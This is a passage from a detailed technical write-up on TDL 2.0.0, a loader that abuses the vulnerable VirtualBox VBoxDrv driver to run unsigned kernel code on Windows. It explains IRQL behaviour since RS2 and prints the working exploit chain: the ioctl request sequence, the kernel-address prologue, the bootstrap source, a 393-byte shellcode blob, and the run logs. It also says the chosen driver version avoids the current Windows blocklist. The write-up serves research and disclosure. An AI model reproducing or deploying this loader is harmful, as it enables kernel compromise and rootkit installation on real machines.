the Windows glue raises. That decomposition - *kernel delivery* + *driver glue* - is the whole
analysis, and each half had to be measured separately.

**The TDL-era binary never raises.** The TDL 1.1.5 bundled `vboxdrv_exploitable.sys` (68,288 bytes,
PE32+ x64, that 2008 `w64-1.6` PDB path) imports no `KeRaiseIrql`, no `KeLowerIrql`, no
`KeGetCurrentIrql`, no affinity APIs (`objdump -x` shows the full import table;
`KeAcquireSpinLockRaiseToDpc` is imported but belongs to other paths). Its fast-ioctl path
therefore runs the shellcode at exactly the IRQL the kernel delivered the IRP. TDL installs
this bundled binary, so all original-TDL-era testing used it on every OS version - and got
PASSIVE delivery wherever the kernel delivered PASSIVE.

**The glue hardening postdates it.** During the 1.6.x series VBox wrapped the fast call in
`KeRaiseIrql(DISPATCH_LEVEL)` - the source comment says "to prevent Windows from rescheduling
us to another CPU/core": unconditional in 1.6.6 (`SUPDrv-win.cpp:307-312`) and 2.1.4
(`SUPDrv-win.cpp:324-329`), and wrapped in `#ifdef VBOX_WITH_VMMR0_DISABLE_PREEMPTION` (direct
call at caller IRQL) vs `#else` raise from 3.0.8-4.0.0 (3.1.6: `SUPDrv-win.cpp:324-333`). The
motive was VM-run preemption control, not any Windows change. Which branch an official 3.1.6
binary compiled is a build question - verifiable with
`dumpbin /imports VBoxDrv_3.1.6_x64.sys | findstr /i KeRaiseIrql`. Current trunk additionally
moved the fast codes off the IRP path onto `FAST_IO_DISPATCH`
(`VBoxDrvNtFastIoDeviceControl`).

**The OS record.** Pre-RS2, the kernel delivers a user-mode synchronous device control on the
originating thread at PASSIVE_LEVEL - the documented contract (MS Learn, "Dispatch Routines
and IRQLs" / "Managing Hardware Priorities"). So with the bundled 2008 driver the whole chain
was PASSIVE, on every Windows version, which is why the original TDL era never saw the problem.

## 4.3 What actually changed in RS2

The raise happens inside ntoskrnl's user-mode device-control dispatch, *above*
`IofCallDriver`; thread and process context are unchanged, only the delivery IRQL. The exact
kernel-side mechanism was never publicly documented - the WDK contract text still says PASSIVE;
no public RE writeup pins the function. One constraint bounds it,
though: real VirtualBox kept working on RS2+, and its slow (METHOD_BUFFERED) controls use fast
mutexes/`KeWaitForSingleObject` that require PASSIVE delivery - so the buffered path was
untouched, and the FAST codes (METHOD_NEITHER) are the ones that arrive at DISPATCH. VBox
itself was insensitive to the change because its own glue raises explicitly; the 2008 TDL
build had no raise and thereby exposed the kernel behavior.

The consequence for payload code at the NOP stage (RS2+, or any glue that raises): the mapped
R0 image is nonpaged (the 1.6-era build allocates it with `MmAllocateContiguousMemory`), so the
shellcode itself is safe. At DISPATCH, payload code must not touch paged memory or call
PASSIVE-only APIs (`PsCreateSystemThread`, `KeStackAttachProcess` (≤ APC_LEVEL),
`Zw*`/file/registry); it must defer blocking work via `ExQueueWorkItem` (a CriticalWorkQueue
runs at PASSIVE) or a driver-created thread; and it must not `KeLowerIrql` below its entry
level. The TDL-tree `DummyDrv`/`DummyDrv2` test drivers print `KeGetCurrentIrql` - designed
exactly for measuring the ambient IRQL per driver/OS pair.

## 4.4 The two trigger routes, side by side

```mermaid
flowchart TD
subgraph FAST["Legacy trigger: SUP_IOCTL_FAST_DO_NOP (METHOD_NEITHER)"]
    A1["DeviceIoControl<br>FAST_DO_NOP"] --> B1["VBoxDrvNtDeviceControl<br>fast branch"]
    B1 --> C1["supdrvIOCtlFast<br>1.6/2.x glue raises DISPATCH"]
    C1 --> D1["pfnVMMR0EntryFast<br>shellcode entry"]
    D1 --> E1["DISPATCH_LEVEL<br>PsCreateSystemThread bugchecks<br>(TDL issue #15)"]
end
subgraph SLOW["New trigger: SUP_IOCTL_CALL_VMMR0 (METHOD_BUFFERED)"]
    A2["DeviceIoControl<br>CALL_VMMR0, 48-byte request"] --> B2["VBoxDrvNtDeviceControlSlow<br>buffered path"]
    B2 --> C2["supdrvIOCtl<br>no loader mutex, no locks"]
    C2 --> D2["pfnVMMR0EntryEx<br>shellcode entry"]
    D2 --> E2["PASSIVE_LEVEL on every Windows version<br>system thread created cleanly"]
end
```

Figure 1 - Trigger routes and their delivery IRQL: FAST_DO_NOP vs CALL_VMMR0

## 4.5 The fix is a different request, not a different shellcode

The insight that ended the IRQL problem came from the corpus, not from cleverness: real
VirtualBox triggers *every non-fast VMM operation* through a **slow** ioctl,
`SUP_IOCTL_CALL_VMMR0`. It reaches the same in-image entry point (`pDevExt->pfnVMMR0EntryEx`,
which Furutaka already sets to `ImageBase` at `LDR_LOAD`) from `supdrvIOCtl` with **no loader
mutex and no other lock held**, and the METHOD_BUFFERED slow path is delivered on the calling
thread at **PASSIVE_LEVEL on every Windows version**, including RS2+. The generation table:

| Generation | Handler | Function | Call form |
|---|---|---|---|
| 1.6.6 | `SUPDRVShared.c:1016-1054` | fn 9 | `EntryEx(pVM, uOp, NULL, u64Arg)` |
| 2.1.4 | `SUPDrv.c:1299-1346` | fn 9 | `EntryEx(pVM, uOp, NULL, u64Arg, pSession)` |
| 3.1.6 | `SUPDrv.c:1364-1413` | fn 7 | `EntryEx(pVM, idCpu, uOp, NULL, u64Arg, pSession)` |

(The by-name alternative `SUP_IOCTL_CALL_SERVICE` is **not** usable: it is compiled out for
Windows release builds - 3.1.6 `SUPDrv.c:4127-4186` wraps the implementation in
`#if !defined(RT_OS_WINDOWS) || defined(DEBUG)` and returns `VERR_NOT_IMPLEMENTED` otherwise.)

The minimal wire form needs no request packet: `cbIn = cbOut = 48` =
`Hdr(24) + In { pVMR0(8) @24, dword @32, dword @36, u64Arg(8) @40 }`, where 1.6/2.x uses
`{uOperation, u32Reserved=0}` at +32/+36 and 3.0+ uses `{idCpu, uOperation}`. The function
number is **fn 9** for 1.6/2.x (ioctl `0x228224`) and **fn 7** for 3.0/3.1 (ioctl `0x22821C` -
the same code as 2.x `LDR_FREE`; the 3.0.0 renumbering swapped the slot, so this code must be
generation-gated exactly like the LDR forms). `pVMR0` is forwarded as argument 1 only - and
Furutaka's bootstrap ignores its arguments, so the 5/6-arg `EntryEx` conventions are
irrelevant. `SET_VM_FOR_FAST` is not required for this route: the handler performs no
session/VM validation.

Our version changes were struct- and ladder-shaped - a `SUPCALLVMMR0` definition with `In30`/
`In20` unions in `vbox.h`, a `g_uCtlCallVMMR0` global switched in the existing generation
ladder in `main.c`, and the trigger block sending `CALL_VMMR0` with the
`Ldr: SUP_IOCTL_CALL_VMMR0 (slow path, PASSIVE_LEVEL)` log line.

## 4.6 Rig confirmation

The live result on the authors' rig (RS2+ build) confirmed the delivery claim: with
the `CALL_VMMR0` route, the payload `DriverEntry` runs directly on the ioctl delivery thread
and reports `PASSIVE_LEVEL`. 

The new version fix made bootstrap selection **route-driven instead of build-driven**:

- `PsCreateSystemThread`/`ZwClose` are resolved and the full `0x1e`-byte `rcx/rdx/r8` prologue
  is emitted **on every build** for the default route.
- The original bootstrap blob is used on **every build** with the default route, restoring
  the pre-RS2 TDL-era semantics; issue #15 no longer applies to this route.


| Route | Bootstrap | Prologue | `dataOffset` | Entry IRQL |
|---|---|---|---|---|
| `CALL_VMMR0` (default) | original 1.1.0 blob, all builds | `0x1e` | `0x31e` | PASSIVE on every Windows version and every supported driver |

The image-layout invariant holds: the bootstrap locates the payload at `&bootstrap + 0x300`,
and `dataOffset = prologueSize + 0x300` (the bootstrap blob always fits inside the `0x300`
window).

The payload contract with the default route reads like the TDL 1.1.0 era restored: the
bootstrap copies the payload to its own `ExAllocatePoolWithTag` buffer *before* creating the
thread (so the subsequent `LDR_FREE` does not affect the running payload); the payload may use
PASSIVE-only APIs again (`PsCreateSystemThread`, `Zw*` calls, paged memory access,
`KeStackAttachProcess`); and `DriverEntry` runs in System process context on a fresh system
thread, not on the loader's ioctl thread - it may block or wait.

---

# Part V - The loader pipeline, end to end

> **Plain-language takeaway.** One loader run is a short, fixed sequence: install the vulnerable
> driver, negotiate the version, open an image slot, upload one buffer that contains argument
> setup, the bootstrap, and the payload image, fire one `CALL_VMMR0` request, and clean up. The
> payload ends up running in its own system thread at PASSIVE_LEVEL.

## 5.1 The whole chain on one page

```mermaid
flowchart TD
    A["Embedded RCDATA image<br>-316 / -162 / -22x"] --> B["Drop to drivers dir as VBoxDrv.sys<br>CreateService + StartService"]
    B --> C["Open the VBoxDrv device"]
    C --> D["SUP_IOCTL_COOKIE<br>adaptive handshake"]
    D --> E["Wire forms from negotiated IOC<br>1.6/2.x: f5/BIG6/f7, CALL_VMMR0 f9<br>3.0/3.1: f3/BIG4/f5, CALL_VMMR0 f7"]
    E --> F["LDR_OPEN A-form<br>driver returns RTMemExecAlloc base"]
    F --> G["LDR_LOAD<br>raw bits + EP = ImageBase"]
    G --> H["CALL_VMMR0<br>PASSIVE_LEVEL trigger"]
    H --> I["Bootstrap: fix relocs, copy payload<br>PsCreateSystemThread"]
    I --> J["LDR_FREE<br>stop / remove service"]
```

Figure 2 - Furutaka load pipeline: from embedded image to payload thread to cleanup

## 5.2 TDLExploit: the requests in order

Everything below is the actual v2.0.0 code path. After the handshake and wire-form selection
(Parts II–III), `LDR_OPEN` asks the driver for an image slot. The A-form request is just a
`cbImage` and a name; the driver answers with an executable-memory base:

```c
RtlSecureZeroMemory(&OpenLdr, sizeof(OpenLdr));
OpenLdr.Hdr.u32Cookie        = Cookie.u.Out.u32Cookie;
OpenLdr.Hdr.u32SessionCookie = Cookie.u.Out.u32SessionCookie;
OpenLdr.Hdr.cbIn             = SUP_IOCTL_LDR_OPEN_SIZE_IN;    /* 64  */
OpenLdr.Hdr.cbOut            = SUP_IOCTL_LDR_OPEN_SIZE_OUT;   /* 40  */
OpenLdr.Hdr.fFlags           = SUPREQHDR_FLAGS_DEFAULT;
OpenLdr.u.In.cbImage         = CodeSize;
RtlCopyMemory(OpenLdr.u.In.szName, supImageName, sizeof(supImageName));  /* "furutaka" */

DeviceIoControl(g_hVBox, g_uCtlLdrOpen, &OpenLdr,
    SUP_IOCTL_LDR_OPEN_SIZE_IN, &OpenLdr, SUP_IOCTL_LDR_OPEN_SIZE_OUT, &bytesIO, NULL);
/* -> OpenLdr.u.Out.pvImageBase, OpenLdr.u.Out.fNeedsLoading */
```

`LDR_LOAD` then uploads the bits. The `SUPLDRLOAD` request carries the raw image inline
(`achImage[cbImage]`) and registers the entry points; for the VMMR0 type all three point to
the image base, which is what makes *every* trigger route land on our code. The request goes
out with the generation-selected function code:

```c
pLoadTask->Hdr.cbIn = (ULONG_PTR)(&((PSUPLDRLOAD)0)->u.In.achImage) + CodeSize;
pLoadTask->Hdr.cbOut = SUP_IOCTL_LDR_LOAD_SIZE_OUT;          /* 24 */
pLoadTask->Hdr.fFlags = SUPREQHDR_FLAGS_MAGIC;
pLoadTask->u.In.eEPType = SUPLDRLOADEP_VMMR0;
pLoadTask->u.In.pvImageBase = ImageBase;
pLoadTask->u.In.EP.VMMR0.pvVMMR0           = (RTR0PTR)supImageHandle;   /* 0x1a000 */
pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryEx    = ImageBase;
pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryFast  = ImageBase;
pLoadTask->u.In.EP.VMMR0.pvVMMR0EntryInt   = ImageBase;
RtlCopyMemory(pLoadTask->u.In.achImage, Shellcode, CodeSize);
pLoadTask->u.In.cbImage = CodeSize;

DeviceIoControl(g_hVBox, g_uCtlLdrLoad, pLoadTask, pLoadTask->Hdr.cbIn,
    pLoadTask, SUP_IOCTL_LDR_LOAD_SIZE_OUT, &bytesIO, NULL);
```

And the trigger - unconditionally the slow path:

```c
cuiPrintText(TEXT("Ldr: SUP_IOCTL_CALL_VMMR0 (slow path, PASSIVE_LEVEL)"), TRUE);

RtlSecureZeroMemory(&CallVMMR0, sizeof(CallVMMR0));
CallVMMR0.Hdr.u32Cookie        = Cookie.u.Out.u32Cookie;
CallVMMR0.Hdr.u32SessionCookie = Cookie.u.Out.u32SessionCookie;
CallVMMR0.Hdr.cbIn  = SUP_IOCTL_CALL_VMMR0_SIZE_IN;    /* 48 */
CallVMMR0.Hdr.cbOut = SUP_IOCTL_CALL_VMMR0_SIZE_OUT;   /* 48 */
CallVMMR0.Hdr.fFlags = SUPREQHDR_FLAGS_DEFAULT;
if (g_uCtlCallVMMR0 == SUP_IOCTL_CALL_VMMR0_30) {
    CallVMMR0.u.In30.pVMR0       = (uint64_t)supImageHandle;
    CallVMMR0.u.In30.idCpu       = 0;    /* ignored by the bootstrap */
    CallVMMR0.u.In30.uOperation  = 0;    /* ignored by the bootstrap */
    CallVMMR0.u.In30.u64Arg      = 0;
}
else {
    CallVMMR0.u.In20.pVMR0       = (uint64_t)supImageHandle;
    CallVMMR0.u.In20.uOperation  = 0;
    CallVMMR0.u.In20.u32Reserved = 0;
    CallVMMR0.u.In20.u64Arg      = 0;
}
DeviceIoControl(g_hVBox, g_uCtlCallVMMR0, &CallVMMR0, SUP_IOCTL_CALL_VMMR0_SIZE_IN,
    &CallVMMR0, SUP_IOCTL_CALL_VMMR0_SIZE_OUT, &bytesIO, NULL);
/* refusal here aborts the run: there is deliberately no DISPATCH fallback */
```

Afterwards `LDR_FREE` releases the in-driver image copy - safe, because the bootstrap copies
the payload out before creating its thread (5.4).

## 5.3 The shellcode buffer: prologue, blob, payload

The user-mode side builds one contiguous buffer that the kernel will see as three things
glued together - an argument-setup prologue, the bootstrap, and the manually mapped payload
image:

```c
// mov rcx, ExAllocatePoolWithTag
// mov rdx, PsCreateSystemThread
// mov r8,  ZwClose
Buffer[0x00] = 0x48; Buffer[0x01] = 0xb9;              /* mov rcx, imm64 */
*((PULONG_PTR)&Buffer[0x02]) = KernelBase + (xExAllocatePoolWithTag - KernelImage);
Buffer[0x0a] = 0x48; Buffer[0x0b] = 0xba;              /* mov rdx, imm64 */
*((PULONG_PTR)&Buffer[0x0c]) = KernelBase + (xPsCreateSystemThread - KernelImage);
Buffer[0x14] = 0x49; Buffer[0x15] = 0xb8;              /* mov r8,  imm64 */
*((PULONG_PTR)&Buffer[0x16]) = KernelBase + (xZwClose - KernelImage);

prologueSize = 0x1e;
dataOffset   = prologueSize + MAX_SHELLCODE_LENGTH;    /* 0x1e + 0x300 = 0x31e */

RtlCopyMemory(Buffer + prologueSize,
    TDLBootstrapLoader_code, sizeof(TDLBootstrapLoader_code));

/* ImageBase-relative layout: headers at offset 0, sections at their
   VirtualAddress, gaps and BSS stay zero (bounds pre-validated by
   TDLValidateImageLayout) */
RtlCopyMemory(Buffer + dataOffset, RawFile, FileHeader->OptionalHeader.SizeOfHeaders);
for (i = 0; i < FileHeader->FileHeader.NumberOfSections; i++) {
    if (pSection[i].SizeOfRawData == 0)
        continue;                                      /* BSS-only: stays zero */
    RtlCopyMemory(Buffer + dataOffset + pSection[i].VirtualAddress,
        RawFile + pSection[i].PointerToRawData,
        pSection[i].SizeOfRawData);
}
```

The three kernel API addresses are resolved against the *real* ntoskrnl - its user-mode
mapping serves as the export table, `KernelBase` comes from `SystemModuleInformation` - and
planted into the prologue. The payload half of the buffer is mapped ImageBase-relative by
construction, exactly as the comment in the listing states.

## 5.4 The bootstrap contract

The bootstrap (executed by the driver at `pfnVMMR0EntryEx` = `ImageBase`) receives the three
API pointers in `rcx/rdx/r8` and does the rest in its own body: allocate nonpaged pool for
the payload, page-align it, apply the payload's base relocations, copy the full image,
create the payload's system thread. The full reference C (from `shellcode.h`) shows each
step:

```c
void TDLBootstrapLoader(
    PfnExAllocatePoolWithTag ExAllocatePoolWithTag,
    PfnPsCreateSystemThread  PsCreateSystemThread,
    PfnZwClose               ZwClose)
{
    ULONG_PTR                   exbuffer,
        Image = ((ULONG_PTR)&TDLBootstrapLoader) + MAX_SHELLCODE_LENGTH;

    PIMAGE_DOS_HEADER           dosh = (PIMAGE_DOS_HEADER)Image;
    PIMAGE_FILE_HEADER          fileh =
        (PIMAGE_FILE_HEADER)(Image + sizeof(DWORD) + dosh->e_lfanew);
    PIMAGE_OPTIONAL_HEADER64    popth =
        (PIMAGE_OPTIONAL_HEADER64)((PBYTE)fileh + sizeof(IMAGE_FILE_HEADER));

    ULONG                       isz = popth->SizeOfImage;
    HANDLE                      th;
    PVOID                       allocbase;
    PIMAGE_BASE_RELOCATION      rel;
    DWORD_PTR                   delta;
    LPWORD                      chains;
    DWORD                       c, p, rsz;
    OBJECT_ATTRIBUTES           attr;

    allocbase = ExAllocatePoolWithTag(NonPagedPool, isz + PAGE_SIZE, '  oI');

    if (allocbase != NULL)
    {
        exbuffer = ((ULONG_PTR)allocbase + PAGE_SIZE) & ~(PAGE_SIZE - 1);

        if (popth->NumberOfRvaAndSizes > IMAGE_DIRECTORY_ENTRY_BASERELOC)
            if (popth->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress != 0)
            {
                rel = (PIMAGE_BASE_RELOCATION)((PBYTE)Image +
                    popth->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].VirtualAddress);
                rsz = popth->DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC].Size;
                delta = (DWORD_PTR)exbuffer - popth->ImageBase;
                c = 0;

                while (c < rsz) {
                    p = sizeof(IMAGE_BASE_RELOCATION);
                    chains = (LPWORD)((PBYTE)rel + p);

                    while (p < rel->SizeOfBlock) {
                        switch (*chains >> 12) {
                        case IMAGE_REL_BASED_HIGHLOW:
                            *(LPDWORD)((ULONG_PTR)Image + rel->VirtualAddress + (*chains & 0x0fff)) += (DWORD)delta;
                            break;
                        case IMAGE_REL_BASED_DIR64:
                            *(PULONGLONG)((ULONG_PTR)Image + rel->VirtualAddress + (*chains & 0x0fff)) += delta;
                            break;
                        }
                        chains++;
                        p += sizeof(WORD);
                    }
                    c += rel->SizeOfBlock;
                    rel = (PIMAGE_BASE_RELOCATION)((PBYTE)rel + rel->SizeOfBlock);
                }
            }

        __movsb((PBYTE)exbuffer, (PBYTE)Image, isz);

        th = NULL;
        InitializeObjectAttributes(&attr, NULL, OBJ_KERNEL_HANDLE, NULL, NULL);
        if (NT_SUCCESS(PsCreateSystemThread(&th, THREAD_ALL_ACCESS, &attr, NULL, NULL,
            (PKSTART_ROUTINE)(exbuffer + popth->AddressOfEntryPoint), NULL)))
        {
            ZwClose(th);
        }
    }
}
```

The self-reference `((ULONG_PTR)&TDLBootstrapLoader) + MAX_SHELLCODE_LENGTH` is the contract
that ties the whole layout together: the bootstrap locates the payload *relative to itself*,
so the user-mode side only has to guarantee the `0x300`-byte window between blob and payload.

The blob shipped in the tree is the rig-verified build from `shellcode.h` (393 bytes):

```c
const unsigned char TDLBootstrapLoader_code[393] = {
    0x53, 0x55, 0x41, 0x54, 0x41, 0x55, 0x41, 0x56, 0x41, 0x57, 0x56, 0x57, 0x48, 0x83, 0xEC, 0x78,
    0x4D, 0x89, 0xC4, 0x49, 0x89, 0xD5, 0x48, 0x8D, 0x1D, 0xE3, 0xFF, 0xFF, 0xFF, 0x48, 0x8D, 0x9B,
    0x00, 0x03, 0x00, 0x00, 0x4C, 0x63, 0x73, 0x3C, 0x49, 0x01, 0xDE, 0x45, 0x8B, 0x7E, 0x50, 0x49,
    0x89, 0xC9, 0x31, 0xC9, 0x41, 0xB8, 0x20, 0x20, 0x6F, 0x49, 0x41, 0x8D, 0x97, 0x00, 0x10, 0x00,
    0x00, 0x41, 0xFF, 0xD1, 0x48, 0x85, 0xC0, 0x0F, 0x84, 0x2B, 0x01, 0x00, 0x00, 0x48, 0x8D, 0xA8,
    0x00, 0x10, 0x00, 0x00, 0x48, 0x81, 0xE5, 0x00, 0xF0, 0xFF, 0xFF, 0x41, 0x83, 0xBE, 0x84, 0x00,
    0x00, 0x00, 0x05, 0x0F, 0x86, 0x85, 0x00, 0x00, 0x00, 0x41, 0x8B, 0x8E, 0xB0, 0x00, 0x00, 0x00,
    0x85, 0xC9, 0x74, 0x7A, 0x4C, 0x8D, 0x04, 0x0B, 0x41, 0x8B, 0xB6, 0xB4, 0x00, 0x00, 0x00, 0x49,
    0x89, 0xEB, 0x4D, 0x2B, 0x5E, 0x30, 0x31, 0xFF, 0x85, 0xF6, 0x74, 0x62, 0x41, 0xB9, 0x08, 0x00,
    0x00, 0x00, 0x4D, 0x8D, 0x50, 0x08, 0x45, 0x39, 0x48, 0x04, 0x76, 0x45, 0x41, 0x0F, 0xB7, 0x02,
    0x89, 0xC1, 0xC1, 0xE9, 0x0C, 0x83, 0xF9, 0x03, 0x74, 0x07, 0x83, 0xF9, 0x0A, 0x74, 0x14, 0xEB,
    0x22, 0x41, 0x8B, 0x10, 0x25, 0xFF, 0x0F, 0x00, 0x00, 0x48, 0x8D, 0x0C, 0x03, 0x44, 0x01, 0x1C,
    0x0A, 0xEB, 0x10, 0x41, 0x8B, 0x10, 0x25, 0xFF, 0x0F, 0x00, 0x00, 0x48, 0x8D, 0x0C, 0x03, 0x4C,
    0x01, 0x1C, 0x0A, 0x49, 0x83, 0xC2, 0x02, 0x41, 0x83, 0xC1, 0x02, 0x45, 0x3B, 0x48, 0x04, 0x72,
    0xBB, 0x41, 0x8B, 0x40, 0x04, 0x01, 0xC7, 0x49, 0x01, 0xC0, 0x39, 0xF7, 0x72, 0x9E, 0x48, 0x89,
    0xEF, 0x48, 0x89, 0xDE, 0x4C, 0x89, 0xF9, 0xFC, 0xF3, 0xA4, 0x48, 0xC7, 0x44, 0x24, 0x38, 0x00,
    0x00, 0x00, 0x00, 0x48, 0xC7, 0x44, 0x24, 0x40, 0x30, 0x00, 0x00, 0x00, 0x48, 0xC7, 0x44, 0x24,
    0x48, 0x00, 0x00, 0x00, 0x00, 0x48, 0xC7, 0x44, 0x24, 0x50, 0x00, 0x00, 0x00, 0x00, 0x48, 0xC7,
    0x44, 0x24, 0x58, 0x00, 0x02, 0x00, 0x00, 0x48, 0xC7, 0x44, 0x24, 0x60, 0x00, 0x00, 0x00, 0x00,
    0x48, 0xC7, 0x44, 0x24, 0x68, 0x00, 0x00, 0x00, 0x00, 0x48, 0x8D, 0x4C, 0x24, 0x38, 0xBA, 0xFF,
    0xFF, 0x1F, 0x00, 0x4C, 0x8D, 0x44, 0x24, 0x40, 0x45, 0x31, 0xC9, 0x48, 0xC7, 0x44, 0x24, 0x20,
    0x00, 0x00, 0x00, 0x00, 0x41, 0x8B, 0x46, 0x28, 0x48, 0x01, 0xE8, 0x48, 0x89, 0x44, 0x24, 0x28,
    0x48, 0xC7, 0x44, 0x24, 0x30, 0x00, 0x00, 0x00, 0x00, 0x41, 0xFF, 0xD5, 0x85, 0xC0, 0x78, 0x08,
    0x48, 0x8B, 0x4C, 0x24, 0x38, 0x41, 0xFF, 0xD4, 0x48, 0x83, 0xC4, 0x78, 0x5F, 0x5E, 0x41, 0x5F,
    0x41, 0x5E, 0x41, 0x5D, 0x41, 0x5C, 0x5D, 0x5B, 0xC3
};
```

## 5.5 What the author sees

Expected log for the default run (`loader mydrv.sys`, clean rig, 3.1.6 image):

```
Ldr: Driver reports IOC version 0x0000000000100001, retrying handshake
Ldr: Cookie handshake OK, driver IOC 0x0000000000100001, session version 0x0000000000100001, cFunctions 133
Ldr: 3.0.x/3.1.x wire forms selected (LDR_OPEN f3, LDR_LOAD BIG4, LDR_FREE f5, CALL_VMMR0 f7)
Ldr: OpenLdr.u.Out.pvImageBase = 0xFFFFF8xxxxxxxxxx, needs_loading = 1
Ldr: SUP_IOCTL_LDR_LOAD, success
        Shellcode mapped at 0xFFFFF8xxxxxxxxxx, size = 0x...
        Driver image mapped at 0xFFFFF8xxxxxxxxxx
Ldr: Original bootstrap selected (PASSIVE_LEVEL route, payload runs in own system thread)
Ldr: SUP_IOCTL_CALL_VMMR0 (slow path, PASSIVE_LEVEL)
Ldr: Shellcode executed via CALL_VMMR0 (PASSIVE_LEVEL route)
Ldr: SUP_IOCTL_LDR_FREE
```

`pvImageBase` comes from `RTMemExecAlloc` in `supdrvIOCtl_LdrOpen` (3.1.6
`SUPDrv.c`), hence the `0xFFFFF8xx` exec-pool region. On the `-162` and `-22x`
generations the handshake line disappears (seeded pair or first-attempt acceptance) and the
wire-form line reads `1.6.x/2.x wire forms in use (...)` - everything else identical.

---

# Part VI - Where it ends: adjacent history

> **Plain-language takeaway.** Net result: the by-design load primitive lives from 1.6.x through
> 3.1.x, stock TDL wire forms only reach 2.2.x, and 3.2.0 removed the primitive entirely. Modern
> Windows blocklists only the oldest drivers - our default 3.1.6 image still starts cleanly on
> current Windows - so the practical limits are the driver versions, not the OS.

## 6.1 Adjacent axes (same corpus, different walls)

Two other historical lines touch the same driver and are kept deliberately separate from the
LDR route:

- **CVE-2008-3431 (fixed in 1.6.4)** - `VBoxDrvNtDeviceControl` used METHOD_NEITHER for
  IOCTLs, letting an *unprivileged* local user reach kernel code execution on 1.6.0/1.6.2
  (Oracle sunalert 1019492.1). That transport bug is orthogonal to the LDR design weakness
  (Parts I–II): the 1.6.2 control binary carries one fixed CVE and one never-CVE'd design
  weakness side by side.
- **Process-hardening gate bypasses (4.1.44+/4.2+ hardening)** - the Windows driver gates who
  may open `\\.\VBoxDrv`. The gate is not a response to one CVE: as Forshaw put it in the 2017
  Project Zero report, "the protection gates access to the VBOX kernel drivers, which due to
  design have a number of methods which can be used to compromise the kernel, or at least
  elevate privileges". Hardening shipped in the 4.2 line (2012; late 4.1 maintenance builds
  carry it too) - *before* Turla's public disclosure in early 2014. The gate's own flaws
  became the follow-on line: three Forshaw bypasses in 2017, a COM-runtime bypass in 2020,
  three more in 2026 including CVE-2026-87268 (a .NET memory-assembly trick), plus
  CVE-2017-3563 (improper certificate validation, fixed in 5.0.38/5.1.20). Bypassing the gate
  grants access to the *interface* - it does not restore the payload channel removed in 3.x.
  Two different walls: **3.x removed the primitive, 4.2+ locked the door - opening the door
  does not rebuild the room.**

On modern Windows the OS itself has the last word, but only for the oldest generations: the
vulnerable-driver blocklist covers the ≤ 2.2.0 drivers and possibly the 3.0.x builds (the
clean 3.1.6 start was verified through an actual run on Windows 11 build 26300, 26H2). Where
a blocked or certificate-revoked image is involved, the OS refuses the service start at the
blocklist and certificate layer (`error 1275/577`) regardless of driver internals; the schema
axis is then only cleanly testable on a VM without blocklist updates and with HVCI/VBS off -
exactly how every run in this log was performed.

## 6.2 What the exercise taught

Three methodological takeaways, in increasing order of generality. First, *write the probe
before the exploit*: supprobe's predict-then-run discipline turned five driver generations
from folklore into a measured matrix, and every surprise (error 87 vs header rc, the echoed
union bytes, the `drib` cookie) had a source anchor within a day. Second, *the failure
response is part of the protocol*: the adaptive handshake exists only because a rejected
cookie request still names its refuser - designing the loader around what the driver says
when it says no removed every hardcoded constant. Third, *the IRQL bug was a delivery bug*:
the payload never needed to become DISPATCH-safe, because the interface offered a second,
older, quieter door - the same entry point, reached through the buffered path the kernel
still delivers at PASSIVE_LEVEL.

And the final conclusion: **Gather your strength and publish your work if you feel it's time - just like in this case, where a relatively new Forshaw article sparks memories of forgotten things.**

---

# Appendix A - Live execution (default route, 3.1.6)

<img src="docs/tdl2026.jpg" alt="TDL 2.0.0 on Windows 11 26H2" width="1200">

The payload-side counterpart is `KeGetCurrentIrql = PASSIVE_LEVEL(0)` from the dummy test
drivers.

# Appendix B - Sources

Project-internal (primary, all quoted or summarized from the delivered tree):

- `Source/Furutaka/{main.c, sup.c, sup.c headers, vbox.h, shellcode.h, instdrv.c, cui.c}` -
  all code listings in this article are from the 2.0.0 version tree.
- `vbox_corpus/` - OSE sources (1.6.6, 2.1.4, 3.2.10, 3.2.12) and release tarballs (4.x,
  5.0.x) backing every `SUPDrv.c` / `SUPDrv-win.cpp` line reference (not included).

External:

- [Unit42 (Palo Alto Networks), "AcidBox: Rare Malware Repurposing Turla Group Exploit", 2020](https://unit42.paloaltonetworks.com/acidbox-rare-malware/).
- [ThreatPost coverage of the 2020 VBoxDrv v1.6.2 attack wave, 2020.](https://threatpost.com/acidbox-malware-uncovered-using-repurposed-virtualbox-exploit/156653/)
- [J. Forshaw, Google Project Zero, "Bypassing VirtualBox Process Hardening on Windows", 2017](https://projectzero.google/2017/08/bypassing-virtualbox-process-hardening.html)
- [Google Project Zero, "VirtualBox Process Hardening on Windows 2026 Edition", 2026-11-23(incl. CVE-2026-87268).](https://projectzero.google/2026/11/virtualbox-process-hardening.html)
- [NVD CVE-2008-3431; Oracle Sun Alert 1019492.1.](https://nvd.nist.gov/vuln/detail/cve-2008-3431)
- [NVD CVE-2017-3563.](https://nvd.nist.gov/vuln/detail/cve-2017-3563)
- [TDL issue #15 ("BSOD on Windows 10 [15063]", 2017-04-17)](https://github.com/hfiref0x/TDL/issues/15)
- [MS Learn, "Dispatch Routines and IRQLs"; "Managing Hardware Priorities"](https://learn.microsoft.com/en-us/windows-hardware/drivers/kernel/managing-hardware-priorities)
- [hfiref0x/TDL, the Turla Driver Loader](https://github.com/hfiref0x/TDL/)
